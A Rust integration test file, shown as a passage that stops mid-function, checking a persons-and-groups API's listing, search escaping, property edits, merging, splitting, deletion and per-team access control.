//! Every endpoint: success, invalid input, no credentials, no permission, and a team
//! of someone else.

use std::collections::BTreeMap;
use std::sync::Arc;

use app_core::persons::{GroupChange, MergeKind, PersonStore, person_uuid};
use app_core::testing::FakeTeams;
use axum::Router;
use axum::body::Body;
use axum::http::{Method, Request, StatusCode};
use chrono::{DateTime, Utc};
use http_body_util::BodyExt;
use serde_json::{Value, json};
use tower::ServiceExt;
use tower_http::compression::CompressionLayer;
use uuid::Uuid;

use super::support::{Setup, at, change, merge, object};

struct Api {
    app: Router,
    setup: Setup,
    credentials: String,
}

impl Api {
    async fn new() -> Self {
        Self::of(Setup::new().await)
    }

    fn of(setup: Setup) -> Self {
        let (app, _) = crate::routes().split_for_parts();
        Self {
            app: app.with_state(setup.context.clone()),
            credentials: format!("Test {}", setup.team()),
            setup,
        }
    }

    /// `path` comes after `/api/projects/{team}/`.
    async fn send(&self, call: &Call, credentials: Option<&str>, team: i64) -> (StatusCode, Value) {
        let uri = match call.1.starts_with("http") {
            true => call.1.split_once("8000").unwrap().1.to_owned(),
            false => format!("/api/projects/{team}/{}", call.1),
        };
        let mut request = Request::builder().method(call.0.clone()).uri(uri);
        if let Some(credentials) = credentials {
            request = request.header("authorization", credentials);
        }
        let body = match &call.2 {
            Value::Null => Body::empty(),
            body => {
                request = request.header("content-type", "application/json");
                Body::from(body.to_string())
            }
        };
        let response = self
            .app
            .clone()
            .oneshot(request.body(body).unwrap())
            .await
            .unwrap();
        let status = response.status();
        let body = response.into_body().collect().await.unwrap().to_bytes();
        (status, serde_json::from_slice(&body).unwrap_or_default())
    }

    /// The rows of a file by the names of its columns, read like a spreadsheet does.
    async fn file(&self, path: &str) -> Vec<BTreeMap<String, String>> {
        let uri = format!("/api/projects/{}/{path}", self.setup.team());
        let request = Request::builder().uri(uri);
        let request = request.header("authorization", &self.credentials);
        let request = request.body(Body::empty()).unwrap();
        let response = self.app.clone().oneshot(request).await.unwrap();
        assert_eq!(response.status(), 200, "{path}");
        let kind = response.headers()["content-type"].to_str().unwrap();
        assert!(kind.starts_with("text/csv"), "{kind}");
        let body = response.into_body().collect().await.unwrap().to_bytes();
        let mut reader = csv::Reader::from_reader(&body[..]);
        let names = reader.headers().unwrap().clone();
        // The reader refuses a row with another number of cells.
        let rows = reader.records().map(|row| {
            let row = row.unwrap();
            let cells = names.iter().zip(row.iter());
            cells
                .map(|(name, cell)| (name.to_owned(), cell.to_owned()))
                .collect()
        });
        rows.collect()
    }

    async fn call(&self, call: Call) -> (u16, Value) {
        let team = self.setup.team().0;
        let (status, body) = self.send(&call, Some(&self.credentials), team).await;
        (status.as_u16(), body)
    }

    async fn get(&self, path: &str) -> Value {
        let (status, body) = self.call(get(path)).await;
        assert_eq!(status, 200, "{path}: {body}");
        body
    }

    fn uuid(&self, id: &str) -> Uuid {
        person_uuid(self.setup.team(), id)
    }
}

struct Call(Method, String, Value);

fn get(path: &str) -> Call {
    Call(Method::GET, path.into(), Value::Null)
}

fn post(path: impl Into<String>, body: Value) -> Call {
    Call(Method::POST, path.into(), body)
}

fn patch(path: impl Into<String>, body: Value) -> Call {
    Call(Method::PATCH, path.into(), body)
}

fn delete(path: impl Into<String>) -> Call {
    Call(Method::DELETE, path.into(), Value::Null)
}

fn names(page: &Value) -> Vec<&str> {
    let results = page["results"].as_array().unwrap().iter();
    results.map(|row| row["name"].as_str().unwrap()).collect()
}

#[tokio::test]
async fn access() {
    let api = Api::new().await;
    let (setup, team) = (&api.setup, api.setup.team().0);
    setup
        .apply(vec![
            change("p", 0, json!({"a": 1})),
            change("q", 0, json!({})),
        ])
        .await;
    let project = setup.teams[0].project_id;
    setup.store.group_index(project, "company").await.unwrap();
    let group = GroupChange {
        unread: None,
        type_index: 0,
        key: "acme".into(),
        set: object(json!({})),
        timestamp: at(0),
    };
    setup
        .store
        .apply_groups(setup.team(), vec![group])
        .await
        .unwrap();
    let person = format!("persons/{}", api.uuid("p"));
    let property = json!({"key": "a", "value": 2});
    let rename = json!([{"group_type_index": 0, "name_singular": "Company"}]);
    sqlx::query(
        "INSERT INTO group_types (project_id, type_index, group_type) VALUES ($1, 0, 'company')",
    )
    .bind(setup.teams[0].project_id)
    .execute(&setup.context.postgres)
    .await
    .unwrap();
    // The last one deletes the person.
    let calls = [
        (false, get("persons"), 200),
        (false, get(&person), 200),
        (false, get("persons/deletion_status"), 200),
        (
            false,
            post(
                "persons/batch_by_distinct_ids",
                json!({"distinct_ids": ["p"]}),
            ),
            200,
        ),
        (
            false,
            post("persons/batch_by_uuids", json!({"uuids": [api.uuid("p")]})),
            200,
        ),
        (false, get("groups?group_type_index=0"), 200),
        (
            false,
            get("groups/find?group_type_index=0&group_key=acme"),
            200,
        ),
        (false, get("groups_types"), 200),
        (true, patch(&person, json!({"properties": {"b": 1}})), 200),
        (
            true,
            post(format!("{person}/update_property"), property),
            200,
        ),
        (
            true,
            post(format!("{person}/delete_property"), json!({"$unset": "a"})),
            200,
        ),
        (false, get(&format!("{person}/cohorts")), 200),
        (false, get("persons/export"), 200),
        (
            true,
            post(
                "groups/update_property?group_type_index=0&group_key=acme",
                json!({"key": "a", "value": 1}),
            ),
            200,
        ),
        (
            true,
            post("groups", json!({"group_type_index": 0, "group_key": "new"})),
            201,
        ),
        (
            true,
            post(
                "groups/delete_property?group_type_index=0&group_key=acme",
                json!({"$unset": "a"}),
            ),
            200,
        ),
        (
            true,
            post(format!("{person}/merge"), json!({"ids": [api.uuid("q")]})),
            200,
        ),
        (true, post(format!("{person}/split"), json!({})), 201),
        (true, patch("groups_types/update_metadata", rename), 200),
        (
            true,
            post("persons/bulk_delete", json!({"distinct_ids": ["unknown"]})),
            202,
        ),
        (true, delete(&person), 202),
    ];
    let other = setup.teams[1].id;
    for (writes, call, success) in calls {
        let name = format!("{} {}", call.0, call.1);
        let mut slash = Call(
            call.0.clone(),
            call.1.replacen('?', "/?", 1),
            call.2.clone(),
        );
        if !slash.1.contains('?') {
            slash.1.push('/');
        }
        let status = async |credentials: Option<String>, team: i64| {
            let (status, body) = api.send(&call, credentials.as_deref(), team).await;
            assert!(
                status.is_success() || body["type"].is_string(),
                "{name}: {body}"
            );
            status.as_u16()
        };
        assert_eq!(status(None, team).await, 401, "{name}");
        let readonly = Some(format!("Test {team} readonly"));
        let expected = if writes { 403 } else { success };
        assert_eq!(status(readonly, team).await, expected, "{name}");
        assert_eq!(
            status(Some(format!("Test {other}")), team).await,
            404,
            "{name}"
        );
        // The person of one team is not found through another one.
        if call.1.contains(&person) || call.1.contains("group_key") {
            assert_eq!(
                status(Some(format!("Test {other}")), other.0).await,
                404,
                "{name}"
            );
        }
        let (slashed, body) = api.send(&slash, None, team).await;
        assert_eq!(
            (slashed.as_u16(), body["type"].is_string()),
            (401, true),
            "{name}/"
        );
        assert_eq!(
            status(Some(api.credentials.clone()), team).await,
            success,
            "{name}"
        );
    }
    assert_eq!(api.call(get(&person)).await.0, 404);
    let mut log: Vec<(String, String, Option<i64>, Value)> = sqlx::query_as(
        "SELECT item_id, action, user_id, detail FROM activity_log
         WHERE team_id = $1 AND scope = 'Person' ORDER BY id",
    )
    .bind(team)
    .fetch_all(&setup.context.postgres)
    .await
    .unwrap();
    // The split undoes the merge, with an id that is made up for the new person.
    let split = log.remove(4);
    assert_eq!(
        (
            split.1.as_str(),
            split.3["new_persons"].as_array().unwrap().len()
        ),
        ("split_person", 1)
    );
    let entry = |action: &str, detail: Value| {
        (
            api.uuid("p").to_string(),
            action.to_owned(),
            Some(1),
            detail,
        )
    };
    let expected = [
        entry("updated", json!({"set": ["b"], "unset": []})),
        entry("updated", json!({"set": ["a"], "unset": []})),
        entry("updated", json!({"set": [], "unset": ["a"]})),
        entry("people_merged_into", json!({"persons": [api.uuid("q")]})),
        entry("deleted", json!({"delete_events": false})),
    ];
    assert_eq!(log, expected);
    let (_, openapi) = crate::routes().split_for_parts();
    let documented: usize = openapi
        .paths
        .paths
        .values()
        .map(|item| {
            [&item.get, &item.post, &item.patch, &item.delete]
                .iter()
                .filter(|o| o.is_some())
                .count()
        })
        .sum();
    assert_eq!(documented, 21);
    api.setup.finish().await;
}

#[tokio::test]
async fn list_and_search() {
    let api = Api::new().await;
    let long = "0190aaaa-bbbb-7ccc-8ddd-eeeeffff0000";
    let changes = vec![
        change(
            "one",
            0,
            json!({"email": "Ada@example.com", "name": "Ada Example"}),
        ),
        change("two", 1, json!({"name": "50%_off \\ sale"})),
        change("three", 2, json!({"email": ""})),
        merge("four", 3, long, MergeKind::Safe),
    ];
    api.setup.apply(changes).await;
    let all = api.get("persons").await;
    // Persons made in one call have no order among them.
    let mut found = names(&all);
    found.sort_unstable();
    assert_eq!(
        found,
        ["50%_off \\ sale", "Ada@example.com", "four", "three"]
    );
    assert_eq!(
        (&all["next"], &all["previous"]),
        (&Value::Null, &Value::Null)
    );
    let four = all["results"]
        .as_array()
        .unwrap()
        .iter()
        .find(|row| row["name"] == "four");
    let four = four.unwrap();
    assert_eq!(
        four["distinct_ids"],
        json!(["four", long]),
        "readable ids first"
    );
    assert_eq!(four["is_identified"], true);
    assert_eq!(four["created_at"], "2025-06-15T15:06:43Z");

    let one = api.uuid("one");
    let ada = "Ada@example.com";
    for (query, expected) in [
        ("search=ada%40EXAMPLE", vec![ada]),
        ("search=exam", vec![ada]),
        ("search=one", vec![ada]),
        ("search=on", vec![]),
        ("search=50%25_off", vec!["50%_off \\ sale"]),
        ("search=5%25off", vec![]),
        ("search=%5C", vec!["50%_off \\ sale"]),
        (&format!("search={one}"), vec![ada]),
        ("distinct_id=two", vec!["50%_off \\ sale"]),
        (&format!("distinct_id={long}"), vec!["four"]),
        ("distinct_id=tw", vec![]),
        ("email=Ada%40example.com", vec![ada]),
        ("email=ada", vec![]),
        ("email=Ada%40example.com&distinct_id=two", vec![]),
        ("search=%00", vec![]),
    ] {
        assert_eq!(
            names(&api.get(&format!("persons?{query}")).await),
            expected,
            "{query}"
        );
    }

    let mut seen = vec![];
    let mut page = api.get("persons?limit=1&search=e").await;
    // Only those with an "e" in the e-mail address or name.
    loop {
        seen.extend(names(&page).into_iter().map(str::to_owned));
        let Some(next) = page["next"].as_str().map(str::to_owned) else {
            break;
        };
        assert!(
            next.starts_with("http://localhost:8000/api/projects/"),
            "{next}"
        );
        page = api.get(&next).await;
    }
    seen.sort_unstable();
    assert_eq!(seen, ["50%_off \\ sale", ada]);

    for query in ["limit=0", "limit=1001", "limit=x", "cursor=x"] {
        assert_eq!(
            api.call(get(&format!("persons?{query}"))).await.0,
            400,
            "{query}"
        );
    }
    api.setup.finish().await;
}

#[tokio::test]
async fn persons_have_the_name_that_the_project_chose() {
    let mut setup = Setup::new().await;
    let mut team = setup.teams[0].clone();
    team.settings = json!({"person_display_name_properties": ["customer", "plan"]});
    setup.context.teams = Arc::new(FakeTeams([Arc::new(team)].into()));
    let api = Api::of(setup);
    let changes = vec![
        change("one", 0, json!({"email": "a@example.com", "customer": 17})),
        change("two", 1, json!({"customer": "", "plan": "pro"})),
        change("three", 2, json!({"email": "c@example.com"})),
    ];
    api.setup.apply(changes).await;
    let all = api.get("persons").await;
    let mut found = names(&all);
    found.sort_unstable();
    assert_eq!(found, ["17", "pro", "three"]);
    api.setup.finish().await;
}

#[tokio::test]
async fn one_person_and_its_properties() {
    let api = Api::new().await;
    api.setup
        .apply(vec![change("p", 0, json!({"a": 1, "b": 2}))])
        .await;
    let path = format!("persons/{}", api.uuid("p"));
    let person = api.get(&path).await;
    assert_eq!(person["distinct_ids"], json!(["p"]));
    let id = person["id"].as_i64().unwrap();
    assert_eq!(api.get(&format!("persons/{id}")).await, person);

    let properties = |body: &Value| super::support::plain(body["properties"].as_object().unwrap());
    let set = patch(
        format!("persons/{id}"),
        json!({"properties": {"a": null, "c": [1.5]}}),
    );
    let (status, body) = api.call(set).await;
    assert_eq!(
        (status, properties(&body)),
        (200, json!({"a": null, "b": 2, "c": [1.5]}))
    );
    let set = post(
        format!("{path}/update_property"),
        json!({"key": "b", "value": null}),
    );
    assert_eq!(properties(&api.call(set).await.1)["b"], Value::Null);
    let several = json!({"properties": {"$browser": "Firefox"}});
    let set = post(format!("{path}/update_property"), several);
    assert_eq!(properties(&api.call(set).await.1)["$browser"], "Firefox");
    let unset = post(
        format!("{path}/delete_property"),
        json!({"$unset": ["a", "c", "none"]}),
    );
    let (_, body) = api.call(unset).await;
    assert_eq!(properties(&body), json!({"b": null, "$browser": "Firefox"}));
    // The store and ClickHouse have the same.
    let stored = api.setup.now("p").await.unwrap().1;
    assert_eq!(stored, properties(&body));
    let row = &api.setup.latest("person", "id").await[&api.uuid("p").to_string()];
    let row: Value = serde_json::from_str(row["properties"].as_str().unwrap()).unwrap();
    assert_eq!(row, body["properties"]);

    let many: serde_json::Map<_, _> = (0..1_001).map(|n| (n.to_string(), json!(n))).collect();
    for (call, attr) in [
        (patch(&path, json!({})), Value::Null),
        (patch(&path, json!({"properties": {}})), json!("properties")),
        (patch(&path, json!({"properties": 5})), Value::Null),
        (
            patch(&path, json!({"properties": many})),
            json!("properties"),
        ),
        (
            patch(&path, json!({"properties": {"x": "x".repeat(700_000)}})),
            json!("properties"),
        ),
        (
            post(format!("{path}/update_property"), json!({"key": "a"})),
            json!("value"),
        ),
        (
            post(format!("{path}/update_property"), json!({"value": 1})),
            json!("key"),
        ),
        (
            post(format!("{path}/delete_property"), json!({})),
            Value::Null,
        ),
        (
            post(format!("{path}/delete_property"), Value::Null),
            Value::Null,
        ),
    ] {
        let (status, body) = api.call(call).await;
        assert_eq!((status, &body["attr"]), (400, &attr), "{body}");
    }
    for unknown in [
        "persons/5",
        "persons/x",
        &format!("persons/{}", Uuid::nil()),
    ] {
        assert_eq!(api.call(get(unknown)).await.0, 404, "{unknown}");
        let set = patch(unknown, json!({"properties": {"a": 1}}));
        assert_eq!(api.call(set).await.0, 404, "{unknown}");
        assert_eq!(api.call(delete(unknown)).await.0, 404, "{unknown}");
        let split = post(format!("{unknown}/split"), json!({}));
        assert_eq!(api.call(split).await.0, 404, "{unknown}");
    }
    api.setup.finish().await;
}

#[tokio::test]
async fn deletion() {
    let api = Api::new().await;
    let ids = ["a", "b", "c", "d", "e"];
    api.setup
        .apply(ids.iter().map(|id| change(id, 0, json!({}))).collect())
        .await;
    let path = |id: &str| format!("persons/{}", api.uuid(id));
    let refused = delete(format!("{}?keep_person=1", path("a")));
    let (status, body) = api.call(refused).await;
    assert_eq!(
        (status, &body["type"]),
        (400, &json!("validation_error")),
        "{body}"
    );
    let jobs = || api.setup.jobs.0.lock().unwrap().len();
    let quiet = delete(format!("{}?delete_events=false", path("a")));
    assert_eq!((api.call(quiet).await.0, jobs()), (202, 0));
    let events = delete(format!("{}?delete_events=true", path("b")));
    assert_eq!((api.call(events).await.0, jobs()), (202, 1));
    let deletions = "SELECT count(*) FROM person_deletions WHERE team_id = $1 AND delete_events";
    assert_eq!(api.setup.number(deletions).await, 1);

    let gone = api.get("persons/deletion_status/?status=pending").await;
    assert_eq!(
        (&gone["count"], &gone["results"][0]["person_uuid"]),
        (&json!(1), &json!(api.uuid("b")))
    );
    assert_eq!(gone["results"][0]["status"], "pending");
    for (query, count) in [
        ("status=completed".to_owned(), 0),
        (format!("person_uuid={}", api.uuid("a")), 0),
        (format!("status=all&person_uuid={}", api.uuid("b")), 1),
    ] {
        let found = api.get(&format!("persons/deletion_status?{query}")).await;
        assert_eq!(found["count"], count, "{query}");
    }
    assert_eq!(
        api.call(get("persons/deletion_status?status=x")).await.0,
        400
    );

    let (c, d) = (api.uuid("c").to_string(), api.uuid("d").to_string());
    let ids = json!({"distinct_ids": ["c", "d", "nobody"]});
    let (_, found) = api.call(post("persons/batch_by_distinct_ids/", ids)).await;
    let found = found["results"].as_object().unwrap();
    assert_eq!(found.len(), 2);
    assert_eq!(
        (&found["c"]["uuid"], &found["d"]["uuid"]),
        (&json!(c), &json!(d))
    );
    let ids = json!({"uuids": [c, api.uuid("nobody")]});
    let (_, found) = api.call(post("persons/batch_by_uuids/", ids)).await;
    assert_eq!(found["results"].as_object().unwrap().len(), 1);
    assert_eq!(found["results"][&c]["distinct_ids"], json!(["c"]));
    let (status, _) = api
        .call(post("persons/batch_by_uuids", json!({"uuids": ["x"]})))
        .await;
    assert_eq!(status, 400);

    let id = api.get(&path("c")).await["id"].clone();
    let bulk = json!({"ids": [id, api.uuid("d"), api.uuid("a")], "delete_events": true});
    let (status, body) = api.call(post("persons/bulk_delete", bulk)).await;
    let expected = json!({
        "persons_found": 2, "persons_deleted": 2, "events_queued_for_deletion": true,
        "recordings_queued_for_deletion": false,
    });
    assert_eq!((status, body, jobs()), (202, expected, 2));
    let bulk = json!({"distinct_ids": ["e", "nobody"], "delete_recordings": true});
    let (_, body) = api.call(post("persons/bulk_delete", bulk)).await;
    assert_eq!(body["recordings_queued_for_deletion"], true, "{body}");
    // One look at once, and one later.
    assert_eq!((&body["persons_deleted"], jobs()), (&json!(1), 4));
    assert_eq!(names(&api.get("persons").await), [] as [&str; 0]);

    for wrong in [
        json!({}),
        json!({"ids": []}),
        json!({"ids": ["x"]}),
        json!({"ids": [1], "distinct_ids": ["a"]}),
        json!({"distinct_ids": vec!["a"; 1_001]}),
        json!({"distinct_ids": ["a"], "keep_person": true}),
    ] {
        let (status, _) = api.call(post("persons/bulk_delete", wrong.clone())).await;
        assert_eq!(status, 400, "{wrong}");
    }
    api.setup.finish().await;
}

#[tokio::test]
async fn splitting() {
    let api = Api::new().await;
    let setup = &api.setup;
    let changes = ["b", "c", "d"].map(|id| merge("a", 1, id, MergeKind::Safe));
    let first = [change("a", 0, json!({"x": 1}))];
    setup
        .apply(first.into_iter().chain(changes).collect())
        .await;
    let path = format!("persons/{}/split", api.uuid("a"));
    for (wrong, attr) in [
        (
            json!({"distinct_ids_to_split": []}),
            json!("distinct_ids_to_split"),
        ),
        (
            json!({"distinct_ids_to_split": ["a", "x"]}),
            json!("distinct_ids_to_split"),
        ),
        (
            json!({"distinct_ids_to_split": ["a", "b", "c", "d"]}),
            json!("distinct_ids_to_split"),
        ),
        (json!({"main_distinct_id": "x"}), json!("main_distinct_id")),
        (
            json!({"main_distinct_id": "a", "distinct_ids_to_split": ["b"]}),
            Value::Null,
        ),
        (json!({"main_distinct_id": 5}), Value::Null),
    ] {
        let (status, body) = api.call(post(&path, wrong)).await;
        assert_eq!((status, &body["attr"]), (400, &attr), "{body}");
    }
    let some = post(&path, json!({"distinct_ids_to_split": ["b"]}));
    assert_eq!(api.call(some).await, (201, json!({"success": true})));
    let kept = Some((api.uuid("a"), json!({"x": 1})));
    assert_eq!(setup.now("b").await, Some((api.uuid("b"), json!({}))));
    assert_eq!(setup.now("c").await, kept);

    // `a` goes, and its uuid stays with the person that had it.
    let but = post(&path, json!({"main_distinct_id": "c"}));
    assert_eq!(api.call(but).await.0, 201);
    assert_eq!(setup.now("c").await, kept);
    assert_eq!(setup.now("d").await.unwrap().0, api.uuid("d"));
    let a = setup.now("a").await.unwrap();
    assert!(a.0 != api.uuid("a") && a.1 == json!({}));
    let overrides = setup.latest("override", "distinct_id").await;
    for id in ["a", "b", "c", "d"] {
        let now = setup.now(id).await.unwrap().0;
        assert_eq!(overrides[id]["person_id"], json!(now), "{id}");
    }
    assert_eq!(setup.latest("person", "id").await.len(), 4);

    // They can be merged again.
    let results = setup.apply(vec![merge("c", 5, "a", MergeKind::Safe)]).await;
    assert_eq!(results[0].refused, None);
    assert_eq!(setup.now("a").await, kept);
    api.setup.finish().await;
}

#[tokio::test]
async fn groups() {
    let api = Api::new().await;
    let setup = &api.setup;
    let project = setup.teams[0].project_id;
    for name in ["company", "project"] {
        setup.store.group_index(project, name).await.unwrap();
    }
    let group = |type_index, key: &str, set| GroupChange {
        unread: None,
        type_index,
        key: key.into(),
        set: object(set),
        timestamp: at(0),
    };
    let changes = vec![
        group(0, "a/1", json!({"name": "Acme"})),
        group(0, "b 2", json!({"name": "Bolt"})),
        group(0, "c&3", json!({})),
        group(1, "a/1", json!({"name": "other type"})),
    ];
    setup
        .store
        .apply_groups(setup.team(), changes)
        .await
        .unwrap();
    let keys = |page: &Value| -> Vec<String> {
        let rows = page["results"].as_array().unwrap().iter();
        rows.map(|row| row["group_key"].as_str().unwrap().to_owned())
            .collect()
    };
    for (query, expected) in [
        ("group_type_index=0", vec!["a/1", "b 2", "c&3"]),
        ("group_type_index=0&search=acm", vec!["a/1"]),
        ("group_type_index=0&search=C%26", vec!["c&3"]),
        ("group_type_index=0&group_key=2", vec!["b 2"]),
        ("group_type_index=0&group_key=acme", vec![]),
        ("group_type_index=4", vec![]),
    ] {
        assert_eq!(
            keys(&api.get(&format!("groups?{query}")).await),
            expected,
            "{query}"
        );
    }
    let first = api.get("groups?group_type_index=0&limit=2").await;
    let next = first["next"].as_str().unwrap();
    assert_eq!(keys(&api.get(next).await), ["c&3"]);
    let one = api
        .get("groups/find?group_type_index=0&group_key=a%2F1")
        .await;
    let expected = json!({
        "group_type_index": 0, "group_key": "a/1", "group_properties": {"name": "Acme"},
        "created_at": "2025-06-15T15:06:40Z",
    });
    assert_eq!(one, expected);
    for (path, status) in [
        ("groups", 400),
        ("groups?group_type_index=x", 400),
        ("groups?group_type_index=0&limit=0", 400),
        ("groups/find?group_type_index=0", 400),
        ("groups/find?group_type_index=0&group_key=none", 404),
    ] {
        assert_eq!(api.call(get(path)).await.0, status, "{path}");
    }

    let rename = |names: Value| patch("groups_types/update_metadata", names);
    let both = json!([{"group_type_index": 1, "name_singular": "Space", "name_plural": "Spaces"}]);
    assert_eq!(api.call(rename(both)).await.0, 200);
    let one = json!([{"group_type_index": 1, "name_singular": null}]);
    let (_, types) = api.call(rename(one)).await;
    let expected = json!([
        {"group_type": "company", "group_type_index": 0, "name_singular": null,
            "name_plural": null},
        {"group_type": "project", "group_type_index": 1, "name_singular": null,
            "name_plural": "Spaces"},
    ]);
    assert_eq!(types, expected);
    let long = "x".repeat(401);
    for (names, status) in [
        (json!({}), 400),
        (json!([{"name_plural": "x"}]), 400),
        (json!([{"group_type_index": 0, "name_plural": long}]), 400),
        // The first one is not changed either.
        (
            json!([{"group_type_index": 0, "name_plural": "x"}, {"group_type_index": 3}]),
            404,
        ),
    ] {
        assert_eq!(api.call(rename(names.clone())).await.0, status, "{names}");
    }
    assert_eq!(api.get("groups_types").await, expected);
    api.setup.finish().await;
}

#[tokio::test]
async fn merging_by_hand() {
    let api = Api::new().await;
    let setup = &api.setup;
    setup
        .apply(vec![
            merge("a", 0, "a2", MergeKind::Safe),
            change("a", 0, json!({"plan": "free", "x": 1})),
            merge("b", 1, "b2", MergeKind::Safe),
            change("b", 1, json!({"plan": "pro"})),
            change("c", 2, json!({})),
        ])
        .await;
    let person = async |id: &str| setup.now(id).await.unwrap().0;
    let (a, b, c) = (person("a").await, person("b").await, person("c").await);
    let path = format!("persons/{b}/merge");
    for (path, ids, status) in [
        (&path, json!([]), 400),
        (&path, json!([b]), 400),
        (&path, json!(["x"]), 400),
        (&path, json!([Uuid::new_v4()]), 400),
        (
            &format!("persons/{}/merge", Uuid::new_v4()),
            json!([a]),
            404,
        ),
    ] {
        let call = post(path, json!({"ids": ids}));
        assert_eq!(api.call(call).await.0, status, "{ids}");
    }
    let call = post(&path, json!({"ids": [a, c]}));
    let other = format!("Test {}", setup.teams[1].id);
    assert_eq!(api.send(&call, Some(&other), setup.team().0).await.0, 404);
    assert_eq!(api.send(&call, None, setup.team().0).await.0, 401);
    let (status, merged) = api.call(call).await;
    assert_eq!((status, &merged["uuid"]), (200, &json!(b)));
    let mut ids: Vec<String> = serde_json::from_value(merged["distinct_ids"].clone()).unwrap();
    ids.sort();
    assert_eq!(ids, ["a", "a2", "b", "b2", "c"]);
    let properties = setup.now("a2").await.unwrap();
    assert_eq!(properties, (b, json!({"plan": "pro", "x": 1})));
    api.setup.finish().await;
}

#[tokio::test]
async fn group_properties_by_hand() {
    let api = Api::new().await;
    let setup = &api.setup;
    let group = GroupChange {
        unread: None,
        type_index: 1,
        key: "acme".into(),
        set: object(json!({"name": "Acme", "size": 5})),
        timestamp: at(0),
    };
    let changes = vec![group];
    setup
        .store
        .apply_groups(setup.team(), changes)
        .await
        .unwrap();
    let which = "group_type_index=1&group_key=acme";
    let set = |which: &str, body: Value| post(format!("groups/update_property?{which}"), body);
    let unset = |body: Value| post(format!("groups/delete_property?{which}"), body);
    let (status, group) = api
        .call(set(which, json!({"key": "size", "value": [7]})))
        .await;
    assert_eq!(
        (status, &group["group_properties"]["size"]),
        (200, &json!([7]))
    );
    let (_, group) = api.call(unset(json!({"$unset": ["name", "none"]}))).await;
    assert_eq!(group["group_properties"], json!({"size": [7]}));
    let large = json!({"key": "a", "value": "x".repeat(700_000)});
    for (call, status) in [
        (
            set(
                "group_type_index=1&group_key=no",
                json!({"key": "a", "value": 1}),
            ),
            404,
        ),
        (
            set(
                "group_type_index=9&group_key=acme",
                json!({"key": "a", "value": 1}),
            ),
            404,
        ),
        (set("group_key=acme", json!({"key": "a", "value": 1})), 400),
        (set(which, json!({"key": "", "value": 1})), 400),
        (set(which, large), 400),
        (unset(json!({})), 400),
    ] {
        assert_eq!(api.call(call).await.0, status);
    }
    sqlx::query(
        "INSERT INTO group_types (project_id, type_index, group_type) VALUES ($1, 1, 'company')",
    )
    .bind(setup.teams[0].project_id)
    .execute(&setup.context.postgres)
    .await
    .unwrap();
    let new = |index: i64, key: &str, properties: Value| {
        let group = json!({"group_type_index": index, "group_key": key,
            "group_properties": properties});
        post("groups", group)
    };
    let (status, group) = api.call(new(1, "new", json!({"name": "New"}))).await;
    assert_eq!((status, &group["group_key"]), (201, &json!("new")));
    assert_eq!(group["group_properties"], json!({"name": "New"}));
    for (call, status) in [
        (new(1, "acme", json!({})), 409),
        (new(3, "acme", json!({})), 400),
        (new(-1, "acme", json!({})), 400),
        (new(1, " ", json!({})), 400),
        (new(1, "large", json!({"a": "x".repeat(700_000)})), 400),
    ] {
        assert_eq!(api.call(call).await.0, status);
    }
    let call = set(which, json!({"key": "a", "value": 1}));
    let other = format!("Test {}", setup.teams[1].id);
    let readonly = format!("Test {} readonly", setup.team());
    for (auth, status) in [(None, 401), (Some(&other), 404), (Some(&readonly), 403)] {
        let (found, _) = api
            .send(&call, auth.map(|a| a.as_str()), setup.team().0)
            .await;
        assert_eq!(found, status);
    }
    assert_eq!(
        setup.latest("group", "group_key").await["acme"]["properties"],
        r#"{"size":[7]}"#
    );
    api.setup.finish().await;
}

/// With the real engine for queries.
async fn api_with_queries() -> Api {
    use app_query::{engine::Engine, execute::Database};
    let mut api = Api::new().await;
    let context = &mut api.setup.context;
    let engine = Engine::new(
        context.postgres.clone(),
        Database::of(context),
        context.teams.clone(),
        context.persons.clone(),
        1_000_000,
    );
    context.query = std::sync::Arc::new(engine);
    api.app = crate::routes()
        .split_for_parts()
        .0
        .with_state(context.clone());
    api
}

/// As after a move: everybody was stored at once, in another order than they were first
/// seen. While somebody reads the pages, persons come, and others get an earlier time.
#[tokio::test]
async fn persons_are_in_the_order_of_their_first_visit() {
    let api = api_with_queries().await;
    let setup = &api.setup;
    // Two of each time.
    setup
        .execute(
            "INSERT INTO persons (team_id, uuid, created_at, version, properties)
             SELECT $1, gen_random_uuid(), '2026-01-01'::timestamptz - n * 7 % 60 / 2 * interval '1 day',
                 1, jsonb_build_object('name', 'person ' || n) FROM generate_series(1, 60) AS n",
        )
        .await;
    let to_clickhouse = async || {
        let rows: Vec<(Uuid, DateTime<Utc>, i64, String)> = sqlx::query_as(
            "SELECT uuid, created_at, version, properties::text FROM persons WHERE team_id = $1",
        )
        .bind(setup.team())
        .fetch_all(&setup.context.postgres)
        .await
        .unwrap();
        let rows = rows.into_iter().map(|(id, at, version, properties)| {
            let row = json!({"team_id": setup.team(), "id": id, "properties": properties,
                "is_identified": 0, "version": version, "is_deleted": 0,
                "created_at": at.format("%Y-%m-%d %H:%M:%S%.3f").to_string()});
            row.to_string()
        });
        let rows = rows.collect::<Vec<_>>().join("\n");
        let insert = setup
            .context
            .clickhouse
            .statement("INSERT INTO persons FORMAT JSONEachRow");
        insert.insert(rows.into(), None).await.unwrap();
    };
    to_clickhouse().await;
    let time = |person: &Value| {
        let text = person["created_at"].as_str().unwrap();
        text.parse::<DateTime<Utc>>().unwrap()
    };
    for list in ["limit=7", "limit=7&search=person", "limit=7&properties=[]"] {
        let mut waiting: std::collections::HashSet<Uuid> =
            sqlx::query_scalar("SELECT uuid FROM persons WHERE team_id = $1")
                .bind(setup.team())
                .fetch_all(&setup.context.postgres)
                .await
                .unwrap()
                .into_iter()
                .collect();
        let (mut next, mut last, mut twice, mut moved) =
            (Some(format!("persons?{list}")), None, 0, 0);
        while let Some(path) = next {
            let page = api.get(&path).await;
            let persons = page["results"].as_array().unwrap();
            for person in persons {
                assert!(
                    last.is_none_or(|last| time(person) <= last),
                    "{list}: {person}"
                );
                last = Some(time(person));
                let uuid = person["uuid"].as_str().unwrap().parse().unwrap();
                twice += i32::from(!waiting.remove(&uuid));
            }
            next = page["next"].as_str().map(str::to_owned);
            // One that was shown and one that was not get earlier times, and one is new.
            if moved < 3 && next.is_some() {
                moved += 1;
                let shown: Uuid = persons[0]["uuid"].as_str().unwrap().parse().unwrap();
                let change = sqlx::query(
                    "UPDATE persons SET version = version + 1, created_at = created_at - interval '9 days'
                     WHERE team_id = $1 AND uuid = ANY($2)",
                );
                change
                    .bind(setup.team())
                    .bind(vec![shown, *waiting.iter().next().unwrap()])
                    .execute(&setup.context.postgres)
                    .await
                    .unwrap();
                setup
                    .execute(
                        "INSERT INTO persons (team_id, uuid, created_at, version, properties)
                         VALUES ($1, gen_random_uuid(), now(), 1, '{\"name\": \"person new\"}')",
                    )
                    .await;
